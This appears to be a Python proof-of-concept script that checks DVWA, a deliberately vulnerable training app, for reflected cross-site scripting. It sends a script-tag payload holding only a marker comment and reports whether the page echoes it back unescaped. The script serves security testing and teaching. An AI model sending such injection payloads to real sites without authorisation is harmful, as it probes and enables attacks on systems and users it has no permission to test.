#!/usr/bin/env python3
"""
xss_test.py — Reflected XSS detection PoC against DVWA (Low security level)

Sends a unique marker payload and checks whether it comes back unescaped,
proving the app doesn't HTML-encode output. Does not rely on executing
JavaScript in a real browser.

Usage:
    python xss_test.py --url http://localhost --cookie "PHPSESSID=xxxx; security=low"
"""

import argparse
import uuid
import requests


def test_reflected_xss(base_url: str, cookies: dict) -> dict:
    url = f"{base_url}/vulnerabilities/xss_r/"
    marker = f"xsspoc{uuid.uuid4().hex[:8]}"
    payload = f"<script>/*{marker}*/</script>"

    resp = requests.get(url, params={"name": payload}, cookies=cookies)

    reflected_raw = payload in resp.text
    reflected_encoded = f"&lt;script&gt;/*{marker}*/&lt;/script&gt;" in resp.text

    return {
        "payload": payload,
        "reflected_unescaped": reflected_raw,
        "reflected_html_encoded": reflected_encoded,
        "verdict": "VULNERABLE (unescaped reflection)" if reflected_raw else "not indicated at this level",
    }


def main():
    parser = argparse.ArgumentParser(description="Reflected XSS PoC against DVWA")
    parser.add_argument("--url", required=True, help="Base DVWA URL, e.g. http://localhost")
    parser.add_argument("--cookie", required=True, help='Cookie header, e.g. "PHPSESSID=xxxx; security=low"')
    args = parser.parse_args()

    cookies = dict(item.split("=", 1) for item in args.cookie.split("; "))

    print(f"[*] Testing Reflected XSS against {args.url}\n")
    result = test_reflected_xss(args.url, cookies)

    print(f"Payload: {result['payload']}")
    print(f"Reflected unescaped: {result['reflected_unescaped']}")
    print(f"Reflected HTML-encoded: {result['reflected_html_encoded']}")
    print(f"Verdict: {result['verdict']}")


if __name__ == "__main__":
    main()
